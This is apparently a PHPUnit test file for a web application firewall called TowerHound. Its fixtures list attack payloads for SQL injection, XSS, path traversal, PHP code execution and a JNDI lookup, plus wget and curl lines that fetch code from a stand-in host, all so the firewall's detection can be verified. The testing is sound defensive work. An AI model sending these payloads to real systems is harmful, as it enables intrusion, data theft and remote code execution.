<?php

declare(strict_types=1);

namespace TowerHound\Tests;

use TowerHound\Core\Config;
use TowerHound\Core\Firewall;
use TowerHound\Core\Request;
use TowerHound\Core\Rules;

final class RulesTest extends TestCase
{
    public function attacks(): array
    {
        return [
            ["1' UNION SELECT password FROM users-- -", 'sqli'],
            ['1 UNION/**/ALL/**/SELECT 1,2,3', 'sqli'],
            ["1' or '1'='1", 'sqli'],
            ['1 or 1=1--', 'sqli'],
            ['1 AND SLEEP(5)', 'sqli'],
            ['1; DROP TABLE users', 'sqli'],
            ['1 AND extractvalue(1,concat(0x7e,version()))', 'sqli'],
            ['SELECT table_name FROM information_schema.tables', 'sqli'],
            ['<script>alert(1)</script>', 'xss'],
            ['%253Cscript%253E', 'xss'],
            ['<img src=x onerror=alert(1)>', 'xss'],
            ['javascript:alert(document.domain)', 'xss'],
            ['../../../../etc/passwd', 'lfi'],
            ['..\\..\\windows\\win.ini', 'lfi'],
            ['../.env', 'lfi'],
            ['/etc//passwd', 'lfi'],
            ['/etc/./passwd', 'lfi'],
            ['/proc//self/environ', 'lfi'],
            ['..//..//config', 'lfi'],
            ['data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOw==', 'lfi'],
            ['php://filter/convert.base64-encode/resource=index.php', 'lfi'],
            ['<?php system("id"); ?>', 'rce'],
            [';wget http://evil.example/x.sh', 'rce'],
            ['$(curl http://evil.example)', 'rce'],
            ['O:8:"stdClass":0:{}', 'rce'],
            ['${jndi:ldap://evil.example/a}', 'rce'],
        ];
    }

    public function ordinary(): array
    {
        return array_map(static function (string $text): array {
            return [$text];
        }, [
            'hello world', "don't stop me now", 'rock & roll; or 2 = 3', "it's 1=1 math", 'one or two = three',
            'Great post! I would say it is 50/50 -- really. Email me: jane@example.com #thanks',
            'The European Union selected a new committee.', 'Select your size from the dropdown; update your cart.',
            'https://example.com/page?ref=newsletter&utm_source=mail', 'Price: $10 (incl. tax), 20% off', 'C:\\Users\\Public\\file.txt',
            'I love JavaScript: it is great', 'Use <strong>bold</strong> and <em>italic</em> text', '{"title":"Hello","content":"World"}',
            'Café menu — crème brûlée, naïve résumé', 'İstanbul’da şık bir öğle yemeği', "\xff\xfe broken \xc3",
        ]);
    }

    /** @dataProvider attacks */
    public function test_attacks_match(string $payload, string $category): void
    {
        $hit = Rules::find($payload, Rules::parameters());
        $this->assertNotNull($hit);
        $this->assertSame($category, $hit['category']);
    }

    /** @dataProvider ordinary */
    public function test_ordinary_text_passes(string $text): void
    {
        $this->assertNull(Rules::find($text, Rules::parameters()));
    }

    public function test_paths_and_tools(): void
    {
        foreach (['/.env', '/.git/config', '/app/.env.production', '/backup.sql', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/storage/logs/laravel.log'] as $path) {
            $this->assertNotNull(Rules::find($path, Rules::paths()), $path);
        }

        foreach (['/', '/blog/2026/12/hello-world', '/environment', '/storage/photos/a.jpg', '/docs/phpunit'] as $path) {
            $this->assertNull(Rules::find($path, Rules::paths()), $path);
        }

        $this->assertNotNull(Rules::find('sqlmap/1.7.2#stable (https://sqlmap.org)', Rules::agents()));
        $this->assertNull(Rules::find('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0 Safari/537.36', Rules::agents()));
    }

    public function test_html_in_a_form_is_only_logged_until_that_is_changed(): void
    {
        $html = self::request('POST', '/posts', ['body' => '<p>Video</p><iframe src="https://video.example"></iframe>']);
        $this->assertFalse((new Firewall($this->config()))->inspect($html)['refuse']);
        $this->assertTrue((new Firewall($this->config(['firewall' => ['block_html_in_forms' => true]])))->inspect($html)['refuse']);
        // In an address nobody has a reason to send it.
        $this->assertTrue((new Firewall($this->config()))->inspect(self::request('GET', '/?q=%3Cscript%3Ealert(1)'))['refuse']);
    }

    public function test_html_does_not_hide_an_attack_behind_it(): void
    {
        $hit = (new Firewall($this->config()))->inspect(self::request('POST', '/posts', ['a' => '<script>', 'b' => ['c' => "1' UNION SELECT 1"]]));
        $this->assertSame(['form:b:c', true], [$hit['location'], $hit['refuse']]);
    }

    public function test_json_is_inspected_and_passwords_are_not(): void
    {
        $request = self::request('POST', '/api');
        $request->json = ['filter' => ['name' => "x' or '1'='1"]];
        $this->assertSame('json:filter:name', (new Firewall($this->config()))->inspect($request)['location']);
        $this->assertNull((new Firewall($this->config()))->inspect(self::request('POST', '/login', ['password' => "' or '1'='1"])));
    }

    public function test_modes_and_exceptions(): void
    {
        $attack = self::request('POST', '/admin/snippets/7', ['code' => '<?php system("id");']);
        $this->assertFalse((new Firewall($this->config(['firewall' => ['mode' => 'log']])))->inspect($attack)['refuse']);
        $this->assertNull((new Firewall($this->config(['firewall' => ['mode' => 'off']])))->inspect($attack));
        $this->assertNull((new Firewall($this->config(['firewall' => ['except' => ['/admin/snippets/*']]])))->inspect($attack));
        $this->assertNotNull((new Firewall($this->config(['firewall' => ['except' => ['admin']]])))->inspect($attack));
        $around = self::request('POST', '/admin/snippets/../../login', ['code' => '<?php system("id");']);
        $this->assertNotNull((new Firewall($this->config(['firewall' => ['except' => ['admin/snippets/*']]])))->inspect($around));
    }

    public function test_settings_of_the_wrong_kind_count_as_not_set(): void
    {
        $config = new Config(['enabled' => ['x'], 'firewall' => 'nonsense', 'login' => ['max_attempts' => 'many', 'window_minutes' => -5], 'allow' => 'x, 198.51.100.7 ,198.51.100.9/24', 'storage' => []]);
        $this->assertTrue($config->enabled);
        $this->assertSame('block', $config->firewall);
        $this->assertSame([5, 60], [$config->maxAttempts, $config->window]);
        $this->assertSame(['198.51.100.7', '198.51.100.0/24'], $config->allow);
        $this->assertFalse((new Config(['enabled' => 'false']))->enabled);
    }

    /** @param array<array-key, mixed> $form */
    private function inspect(array $form, string $method = 'POST'): ?array
    {
        return (new Firewall($this->config()))->inspect(self::request($method, '/save', $form));
    }

    private static function send(string $body, string $type, string $method = 'POST', bool $anyForm = false): Request
    {
        $request = self::request($method, '/save');
        $stream = fopen('php://temp', 'r+b');
        fwrite($stream, $body);
        rewind($stream);
        $request->read($stream, $type, $anyForm);

        return $request;
    }

    public function test_no_text_keeps_the_rules_busy(): void
    {
        $starts = ["'or", "'or ", "' ", 'or 1=', 'union ', 'sleep(1', 'concat(', '; ', ';insert into a ', ';update a set b ', '< ', '<a ', '<a onload ',
            'javascript:a ', '../', '../a', '/etc', '/etc/', '..//', '/./', 'etc/./', '` ', 'O:1:"a', '/*', '/* ', '/phpunit/', '/phpunit/a/', 'document ', 'eval( '];
        $rules = array_merge(Rules::parameters(), Rules::paths(), Rules::agents());
        $began = microtime(true);
        $size = 65536;

        foreach ($starts as $start) {
            foreach ([$start, $start.str_repeat(' ', 300), $start.str_repeat('a', 300), $start.str_repeat(' ', $size)] as $unit) {
                foreach (['', "='", '('] as $end) {
                    Rules::find(str_repeat($unit, (int) ceil($size / strlen($unit))).$end, $rules);
                }
            }
        }

        // 300 texts. With a single pattern that tries again and again, one of them takes longer than this.
        $this->assertLessThan(ini_get('pcre.jit') ? 10 : 40, microtime(true) - $began);
    }

    public function test_an_attack_cannot_hide_behind_padding(): void
    {
        $attack = "1' UNION SELECT 1";
        $this->assertSame('sqli.union_select', $this->inspect(array_fill(0, 1001, "it's") + ['z' => $attack])['id']);
        $this->assertSame('sqli.union_select', $this->inspect(['a' => str_repeat(' ', 65536).$attack])['id']);
        $this->assertSame('sqli.union_select', $this->inspect(['a' => str_repeat('b', 3000000), 'z' => $attack])['id']);
        $this->assertSame('sqli.union_select', $this->inspect(['a' => ';base64,'.str_repeat('b', 3000000).$attack])['id']);
        $this->assertSame('xss.script_tag', $this->inspect(['a' => '/*'.str_repeat('/*', 40000).'<script>'])['id']);

        $deep = $attack;

        for ($i = 0; $i < 60; $i++) {
            $deep = ['a' => $deep];
        }

        $this->assertSame('sqli.union_select', $this->inspect($deep)['id']);
    }

    public function test_more_than_can_be_looked_at_is_refused(): void
    {
        $large = ['a' => str_repeat("it's ", 500000), 'z' => "1' UNION SELECT 1"];
        $hit = $this->inspect($large);
        $this->assertSame([Rules::LIMIT, 'form:a', true], [$hit['id'], $hit['location'], $hit['refuse']]);
        $this->assertFalse((new Firewall($this->config(['firewall' => ['mode' => 'log']])))->inspect(self::request('POST', '/', $large))['refuse']);
        $this->assertSame(Rules::LIMIT, $this->inspect(array_fill(0, 50001, "it's"))['id']);

        $towerhound = $this->towerhound();
        $this->assertSame(413, $towerhound->check(self::request('POST', '/', $large))->status);
        $this->assertSame(Rules::LIMIT, $towerhound->services()->events->latest(1)[0]['rule']);

        // Files that are encoded in a field, and long lists of plain values, are not what this is about.
        $file = base64_encode(random_bytes(3000000));
        $this->assertNull($this->inspect(['a' => $file, 'b' => 'data:image/png;base64,'.$file]));
        $this->assertNull($this->inspect(['html' => '<p>It\'s me:</p><img src="data:image/png;base64,'.$file.'">']));
        $this->assertNull($this->inspect(array_fill(0, 300000, 'plain')));
        $this->assertNull($this->inspect(array_fill(0, 24000, ['name' => 'An ordinary product', 'price' => '12.50'])));
    }

    public function test_an_encoded_file_may_contain_etc_by_chance(): void
    {
        $file = str_repeat('abc/etc/proc/', 300000).base64_encode(random_bytes(3000));
        $this->assertNull($this->inspect(['a' => $file]));
        $this->assertNull($this->inspect(['a' => 'data:image/png;base64,'.$file]));
        $this->assertNull($this->inspect(['a' => '<p>It\'s me:</p><img src="data:image/png;base64,'.$file.'">']));
        $this->assertNull($this->towerhound()->check(self::request('POST', '/', ['a' => $file])));
    }

    public function test_a_path_is_not_taken_for_an_encoded_file(): void
    {
        foreach (['/etc/passwd', '/etc//passwd', '/etc/./passwd', 'etc/passwd', '/ETC/shadow', '/etc/hosts', '/etc/group', '/proc/self/environ', '/proc//self/environ', '/var/www/etc/passwd'] as $path) {
            foreach ([$path, str_repeat('a', 1000000).'/'.$path] as $value) {
                $this->assertSame('lfi.system_file', $this->inspect(['file' => $value])['id'] ?? null, substr($value, -40));
            }
        }
    }

    public function test_a_pattern_that_gives_up_has_not_found_nothing(): void
    {
        $old = (string) ini_get('pcre.backtrack_limit');
        ini_set('pcre.backtrack_limit', '10');

        try {
            $this->assertSame(Rules::LIMIT, Rules::find(str_repeat('ab', 1000).'c.', [['x', 'x', '/(*NO_JIT)(?:a|b|ab)*c$/']])['id']);
        } finally {
            ini_set('pcre.backtrack_limit', $old);
        }
    }

    public function test_json_is_found_whatever_its_type_says(): void
    {
        $attack = '{"a":"1\u0027 UNION SELECT 1"}';

        foreach (['application/json', 'text/plain', 'application/x-www-form-urlencoded', ''] as $type) {
            $this->assertSame('json:a', (new Firewall($this->config()))->inspect(self::send(" \n".$attack, $type))['location'], $type);
        }

        $deep = str_repeat('{"a":', 400).'"1\u0027 UNION SELECT 1"'.str_repeat('}', 400);
        $this->assertSame('sqli.union_select', (new Firewall($this->config()))->inspect(self::send($deep, 'application/json'))['id']);
        $this->assertSame('sqli.union_select', (new Firewall($this->config()))->inspect(self::send('"1\u0027 UNION SELECT 1"', 'application/json'))['id']);
        $this->assertSame('sqli.union_select', (new Firewall($this->config()))->inspect(self::send("{\"\xff\":1,\"a\":\"1' UNION SELECT 1\"}", 'application/json'))['id']);

        $deeper = str_repeat('[', 600).str_repeat(']', 600);
        $this->assertSame(Rules::LIMIT, (new Firewall($this->config()))->inspect(self::send($deeper, 'application/json'))['id']);
        $this->assertSame(Rules::LIMIT, (new Firewall($this->config()))->inspect(self::send('["'.str_repeat('a', 9000000).'"]', 'text/plain'))['id']);
        $this->assertSame(Rules::LIMIT, (new Firewall($this->config()))->inspect(self::send(str_repeat(' ', 9000000).$attack, 'text/plain'))['id']);

        $this->assertNull((new Firewall($this->config()))->inspect(self::send("\x89PNG".str_repeat('x', 9000000), 'image/png', 'PUT')));
        $this->assertNull((new Firewall($this->config()))->inspect(self::send('', 'application/json')));
    }

    public function test_a_large_file_that_starts_like_json_is_not_refused(): void
    {
        $file = random_bytes(9000000);

        foreach (['{', '[', '"', ' {', "\n[\""] as $start) {
            foreach (['application/octet-stream', 'application/json', ''] as $type) {
                // Laravel does not look into files, CodeIgniter does and notes what was not looked at.
                $this->assertNull((new Firewall($this->config()))->inspect(self::send($start.$file, $type, 'PUT')), $start);
                $hit = (new Firewall($this->config()))->inspect(self::send($start.$file, $type, 'PUT', true));
                $this->assertSame([Rules::LIMIT, 'body', false], [$hit['id'], $hit['location'], $hit['refuse']], $start);
            }
        }

        // What CodeIgniter would read as a form is still looked at.
        $attack = '{"&id='.rawurlencode("1' UNION SELECT 1").'&'.$file;
        $this->assertSame('form:id', (new Firewall($this->config()))->inspect(self::send($attack, 'application/octet-stream', 'PUT', true))['location']);
    }

    public function test_large_json_is_refused_whatever_its_type_says(): void
    {
        $fill = str_repeat('a', 9000000);
        $bodies = [
            '{"a":"'.$fill.'"}', '["'.$fill.'"]', '"'.$fill.'"', '['.str_repeat("1,\r\n\t", 2000000).'1]',
            '{"a":"'.str_repeat("\xff\x7f\u{e9}", 2500000).'"}', // An application can have json_decode() ignore what is not UTF-8.
            '{"a":"\u0000\u0001'.$fill.'"}',
            '{"a":1}'.str_repeat("\0", 9000000), '{"a":1}'.str_repeat("\0\x0B \n", 2500000), // trim() makes JSON of these.
        ];

        foreach ($bodies as $i => $body) {
            foreach (['application/octet-stream', 'image/png', 'application/json', ''] as $type) {
                foreach ([true, false] as $anyForm) {
                    $hit = (new Firewall($this->config()))->inspect(self::send($body, $type, 'PUT', $anyForm));
                    $this->assertSame([Rules::LIMIT, 'json', true], [$hit['id'], $hit['location'], $hit['refuse']], $i.' '.$type);
                }
            }
        }
    }

    public function test_php_does_not_decode_what_is_taken_for_a_file(): void
    {
        $pattern = (new \ReflectionClassConstant(Request::class, 'NOT_JSON'))->getValue();

        for ($i = 0; $i < 32; $i++) {
            foreach (['{"a":"b%sc"}', '{"a%sb":1}', '{"a":%s1}', '[1%s,2]', '{%s"a":1}', '[1]%s1'] as $json) {
                $text = sprintf($json, chr($i));

                if (preg_match($pattern, $text) === 1) {
                    $this->assertNull(json_decode($text, true, 512, JSON_INVALID_UTF8_IGNORE), bin2hex($text));
                } else {
                    $this->assertContains(chr($i), ["\t", "\n", "\r"], bin2hex($text));
                }
            }
        }
    }

    public function test_a_form_that_php_does_not_read(): void
    {
        $request = self::send('a=1&b='.rawurlencode("1' UNION SELECT 1"), 'application/x-www-form-urlencoded', 'PUT');
        $this->assertSame('form:b', (new Firewall($this->config()))->inspect($request)['location']);
    }

    public function test_a_form_of_another_type(): void
    {
        $attack = 'x=1&id='.rawurlencode("1' UNION SELECT 1");

        foreach (['text/plain', '', 'image/png', 'multipart/form-data; boundary=x'] as $type) {
            foreach (['PUT', 'POST'] as $method) {
                $this->assertSame('form:id', (new Firewall($this->config()))->inspect(self::send($attack, $type, $method, true))['location'], $type);
                // Laravel does not take it for a form.
                $this->assertNull((new Firewall($this->config()))->inspect(self::send($attack, $type, $method, false)));
            }
        }

        $this->assertSame('form:id', (new Firewall($this->config()))->inspect(self::send('["'.$attack, 'text/plain', 'PUT', true))['location']);

        // Valid JSON, in which the second "a" replaces the first, is still a form for whoever reads it as one.
        $both = '{"a":"&id=1\'+UNION+SELECT+password+FROM+users&b=","a":1}';

        foreach (['text/plain', 'application/json', 'application/x-www-form-urlencoded'] as $type) {
            $this->assertSame('form:id', (new Firewall($this->config()))->inspect(self::send($both, $type, 'PUT', true))['location'], $type);
        }

        // A large file is not refused, but what was not looked at is noted.
        $file = random_bytes(9000000);
        $file[0] = 'x';
        $hit = (new Firewall($this->config()))->inspect(self::send($file, 'application/octet-stream', 'PUT', true));
        $this->assertSame([Rules::LIMIT, 'body', false], [$hit['id'], $hit['location'], $hit['refuse']]);
        $this->assertNull((new Firewall($this->config()))->inspect(self::send(substr($file, 0, 3000000), 'application/octet-stream', 'PUT', true)));
        $this->assertTrue((new Firewall($this->config()))->inspect(self::send($file, 'application/x-www-form-urlencoded', 'PUT', true))['refuse']);
    }

    public function test_code_in_an_encoded_file(): void
    {
        $code = base64_encode(" <?php system('id');");

        foreach (['data://text/plain;base64,'.$code, 'data://image/png;base64,'.$code, 'data:text/plain;base64,'.$code, 'data:image/png;base64,'.$code, 'data:image/png;base64,'.base64_encode('<?=`id`;')] as $value) {
            $this->assertNotNull($this->inspect(['page' => $value]), $value);
        }

        $picture = base64_encode(random_bytes(200000).' <?= ');
        $this->assertNull($this->inspect(['a' => 'data:image/png;base64,'.$picture, 'b' => 'data:image/svg+xml;base64,'.base64_encode('<?xml version="1.0"?><svg/>')]));
    }

    public function test_which_fields_hold_a_secret(): void
    {
        foreach (['password', 'user_password', 'newPassword', 'password_confirmation', 'pass', 'user_pass', 'userpass', 'newPass', 'pwd', 'passwd', '_token', 'csrf_token', 'api_token', 'csrftoken', 'client_secret', 'clientSecret'] as $name) {
            $this->assertNull($this->inspect([$name => "1' UNION SELECT 1"]), $name);
        }

        foreach (['passenger', 'compass', 'bypass', 'passport_no', 'secretary', 'tokenize', 'passage'] as $name) {
            $this->assertNotNull($this->inspect([$name => "1' UNION SELECT 1"]), $name);
        }
    }

    public function test_the_name_of_a_field_is_logged_in_part(): void
    {
        $this->assertSame(100, strlen($this->inspect([str_repeat('a', 5000) => ['b' => "1' UNION SELECT 1"]])['location']));
    }
}
